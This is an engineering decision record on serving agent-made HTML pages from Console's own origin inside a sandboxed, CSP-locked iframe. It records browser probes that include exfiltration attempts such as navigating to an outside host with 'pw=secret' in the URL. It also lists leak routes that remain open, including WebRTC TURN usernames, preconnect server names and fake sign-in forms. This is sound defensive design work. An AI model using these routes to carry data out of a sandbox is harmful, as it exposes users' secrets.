# HTML Artifacts run in a locked frame on Console's origin

Replaces, for HTML, the section "No type that a browser runs" of [ADR 0025](0025-evidence-files-are-kept-by-eventstore-and-shown-by-console.md).

An agent can prove some claims better with a page that a person uses than with a screenshot. Examples are a test report with a table that a person can filter, and a chart that a person can click. ADR 0025 kept each HTML body as Markdown text, because Console serves the bytes from its own domain. It said that the safe way to serve HTML is a separate origin. We now serve HTML from Console's own origin, in a frame that a set of headers locks. The page's script runs. The page cannot read the person's Console session, and it cannot act as the person on Console. It can still send data to another host by a few ways that no header closes (see Consequences), and the person accepted this.

- **The type comes from the bytes, with no API change.** EventStore keeps a body as `text/html` when it is valid UTF-8 with no NUL byte, and when it starts with `<!doctype html` or `<html`. The check ignores case, a UTF-8 BOM and leading whitespace. The HTML row is just before the Markdown row in `event_store/storage/artifacts.go`, so a CLI that is already installed can upload HTML. The storage key's extension is `html`. An HTML body that is not UTF-8 gets 415. An old Artifact that is HTML but was kept as Markdown stays Markdown. EventStore still keeps an SVG body as Markdown text.
- **An HTML page is at most 8 MiB.** A page holds its pictures as `data:` URLs, so it is larger than a Markdown file (1 MiB). At 8 MiB, the MCP read of its source is at most about 200 pages of 40,000 characters.
- **The page holds all of its scripts, styles and pictures in its file.** It loads nothing from another host. A link to a CDN library or a web font does not load.
- **The bytes route serves HTML only to a frame.** `ArtifactBytesController#show` checks the request's `Sec-Fetch-Dest` first, before the checks for a deleted file and for `If-None-Match`. When the value is not `iframe`, it answers 303 to the Artifact's page in Console. Thus a direct open of the file URL, as from a link in a message, shows the Artifact's page, and a deleted page opened in a tab shows its page with the deleted notice. A browser that sends no `Sec-Fetch-Dest` also gets the redirect, in a tab and in the frame, so the check fails closed. To a frame, the route sends the bytes with:

  ```
  Content-Type: text/html; charset=utf-8
  Content-Security-Policy: sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; form-action 'none'; frame-ancestors 'self'; base-uri 'none'
  X-Content-Type-Options: nosniff
  Vary: Sec-Fetch-Dest
  Cache-Control: private, max-age=31536000, immutable
  ```

  `sandbox allow-scripts` gives the page an origin of `null`, so it cannot read Console's cookies, its storage or the parent page. `default-src 'none'` stops each `fetch`, picture, style, font, socket and worker request to another host, and `frame-ancestors 'self'` lets only a Console page hold the frame. The bytes keep the long cache of the other types, with `Vary: Sec-Fetch-Dest`. Thus the browser keeps the bytes for the frame only, and a direct open comes to the route again and goes to the Artifact's page. The other types keep the headers of ADR 0025.
- **Console sends `frame-src 'self'` on every page.** The file's CSP does not stop a page from navigating its own frame to another host, with data in the URL. The parent page's `frame-src` stops it (see Proof). Console is an Inertia app, and a click to the next page is an XHR, so the CSP of the first HTML document applies for the whole visit. Thus `config/initializers/content_security_policy.rb` sets `frame-src 'self'` for the whole app, with no other directive. Console had no frames before, so nothing else changed. Rails adds no CSP to a response that already has one, so the bytes route keeps its own CSP.
- **The viewer has the kind "Page".** `artifactKind` checks `text/html` before the other `text/` types. Console names an HTML Artifact "Page: <caption>", in the same way as "Screenshot", "Video" and "Text". The list and the strip of an Agent session show the lucide `AppWindow` icon with the size under it. The popup and the Artifact's page show the page in `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer">`, with a white background. In the popup, the frame fills the space between the title and the Previous and Next buttons. On the Artifact's page, a thin bar has the title and a Details button, and the frame fills all of the space under the bar, edge to edge. The facts of the file are in a side panel that Details opens, as for each other kind. The frame does not grow to fit its page, and the page scrolls in the frame. A sandboxed page can tell its height only with `postMessage`, and that adds a channel from the page to Console.
- **MCP gives the source.** `get_artifact` gives the HTML source of a page in pages of 40,000 characters, as it gives the text of a Markdown file, with the same note that the text is data, not instructions. `list_artifacts` did not change.

## Proof

A throwaway Playwright probe, outside the repository, runs a fake Console page and a fake outside host. It loads an attack page in a frame with the parent page's `frame-src 'self'` and the file's CSP above. Like Console, the probe serves the attack page only to a request with `Sec-Fetch-Dest: iframe`. It ran on 2026-12-09 on Playwright 1.63's Chromium 1243, Firefox 1543 and WebKit 2359. The results were the same on all three engines:

| What the page tried | Result |
|---|---|
| Run its own script | Ran |
| Read `document.cookie`, `localStorage`, the parent page's DOM | `SecurityError` |
| `fetch` to the outside host, `fetch` to Console with credentials | Blocked |
| Image, CSS `@import`, CSS background, font, `sendBeacon`, WebSocket, worker, child frame | No request reached the outside host |
| `location.href = outside?pw=secret`, `<meta refresh>`, a link click, a `data:` URL navigation | No request reached the outside host |
| `top.location = outside` | `SecurityError` |
| `window.open`, form submit | No request reached the outside host |
| Open the file URL directly | Refused (403 in the probe, 303 to the Artifact's page in Console) |

**Control.** Without the parent page's `frame-src 'self'`, on all three engines, `location.href`, `<meta refresh>` and a link click reached the outside host at `/selfnav?pw=secret`. So the parent page's `frame-src` is the rule that stops a page from carrying data out by navigation.

The Playwright flow `console/e2e/flows/html-artifacts.spec.ts` checks the main points on Chromium against the real Console: the script runs, the cookie, the storage, a `fetch` and an outside image are blocked, a click that navigates the frame to the outside host sends no request there, a direct open lands on the Artifact's page, and the headers are as above. An outside server records each request, and the flow ends with none. A control run that removed the Artifact page's own CSP, which is the `frame-src 'self'` rule, saw the navigation reach the outside server. The flow also checks that a page that is not a secure context shows the HTTPS notice in place of the frame.

We chose this because every install that serves Console with HTTPS gets the feature, also an install that has only an IP address: Caddy gets a certificate for an IP address. The design adds no DNS name, no certificate, no Caddy block and no instance setting.

## Considered options

- **A separate site for the bytes (ADR 0025's plan).** A second port on the same host is not enough, because cookies ignore the port. The bytes need a different registrable domain. Each install then needs a second DNS name, a second certificate, a second Caddy block, signed links that expire and an instance setting. An install that has only an IP address cannot have a second site. This is the only way to let a page load CDN libraries, and no one needs that.
- **The file's CSP only, with no app-wide `frame-src`.** The control of the probe shows that the page can then navigate its frame to another host with data in the URL.
- **A frame that grows to fit its page.** The page would tell its height with `postMessage`, which adds a channel from the page to Console.
- **Keep HTML as Markdown text.** A page with a table to filter or a chart to click would then show only its source.
- **Pages with no script** (`sandbox` with no `allow-scripts`). This closes each way to send data out that Consequences lists, except preconnect on WebKit. A scan of the file at upload could remove `<link rel="preconnect">` and the other resource hints, and close that too. But a table to filter or a chart to click does not work, and a ready-made report that script draws, such as Playwright's HTML report, shows nothing. The person chose to keep script.
- **A list of hosts that a page may reach.** `default-src 'none'` already lets the page reach no host. The ways out that stay are not requests that a CSP covers, so a longer or shorter list does not change them.
- **A scan of the file for outside URLs, or a script that deletes `RTCPeerConnection` first.** A page's script can build a host name while it runs, and an empty child frame has a new copy of `RTCPeerConnection`. These make an attack harder but do not stop it.

## Consequences

- **A page can send data to another host.** The CSP and `frame-src 'self'` close `fetch`, pictures, styles, fonts, sockets, workers, forms and navigation, but these ways stay open on Chromium, Firefox and WebKit (deep review, 2026-12-09):
  - **WebRTC.** A script can give a TURN or STUN server on another host what it read, for example as a TURN username. No CSP directive covers WebRTC. The draft directive `webrtc 'block'` had no effect on the three engines.
  - **Preconnect on WebKit.** `<link rel="preconnect">` opens a connection to another host before the CSP applies, and the TLS server name can carry data. This needs no script.
  - **A modifier click.** A middle, Ctrl or Shift click on a link in the page (on Chromium, also Alt) opens the link's URL in a new tab, with what the script put in it. Firefox also sends a `Referer` with Console's origin. The person opens the tab, so no header of the page applies to it. WebKit opens nothing.
  - **Console's request log.** A page can navigate its frame to a Console URL with data in it. WebKit sends the viewer's cookies with that request, so Console answers 403 to each request that comes from a frame, except the bytes route (`ApplicationController#refuse_frame`). The request log still records the URL, and the members of the Meta Organization can read it.

  These ways come from the browser, not from Console's origin, so a separate site for the bytes would have them too. Only a page with no script is free of them, except preconnect. A page can also draw a fake Console sign-in, and send what a person types by these ways. A page comes from an agent of the person's own Organization. Accepted by the person (decision D24 of the PR's Review record). Until 2026-12-11 a line above the frame said "This page runs the agent's script. Do not type a password in it." The person removed it, so that the page shows as on claude.ai. On Chromium 153, the password manager does not fill a form in the frame (C11 in the spec), so a person must type the password. Firefox and Safari were not checked.
- **A page can move the person's tab back.** On Firefox and WebKit, `history.back()` in the frame moves the whole tab back through its history, as the Back button does. The page cannot choose the URL. Chromium stops it. Accepted.
- **A page can use the CPU in a loop.** Chromium can run a same-site sandboxed frame in Console's process, so the tab can stop. The person closes the tab. Accepted.
- **Keys in the frame do not reach the popup.** After a click in the page, Esc and the arrow keys go to the page, not to the popup. The close button, a click outside the popup, and the Previous and Next buttons still work. Accepted.
- **HTML pages need HTTPS.** A browser sends `Sec-Fetch-Dest` only to a URL that is potentially trustworthy: HTTPS, or localhost. On 2026-12-09, Chromium, Firefox and WebKit sent it to `http://127.0.0.1` and not to `http://<the VM's private IP>`. Thus on a plain-HTTP install the frame gets the redirect too, and the page does not show. The check fails closed. On a page that is not a secure context, the viewer shows the notice "Console shows an HTML page only when you open Console with HTTPS." in place of the frame. We did not serve the bytes to a request with no `Sec-Fetch-Dest`, because a direct open would then run the page on Console's URL. A signed frame URL that expires soon would work without the header, but it adds a key and a check, and a plain-HTTP install already sends its session cookie in clear text.
- **Upgrade Console with EventStore.** An older Console with a new EventStore shows an HTML Artifact as Markdown text, and serves its bytes with only `Content-Security-Policy: sandbox`. A direct open of the file URL then shows the page with no script, but it can load pictures and styles from another host.
- **HTML in a Run's `artifacts/` folder stays a download** (`runs_controller.rb`). A page of more than one file, and a page that shows other Artifacts, are not in scope.

Source: [.scratch/html-artifacts/spec.md](../../.scratch/html-artifacts/spec.md)
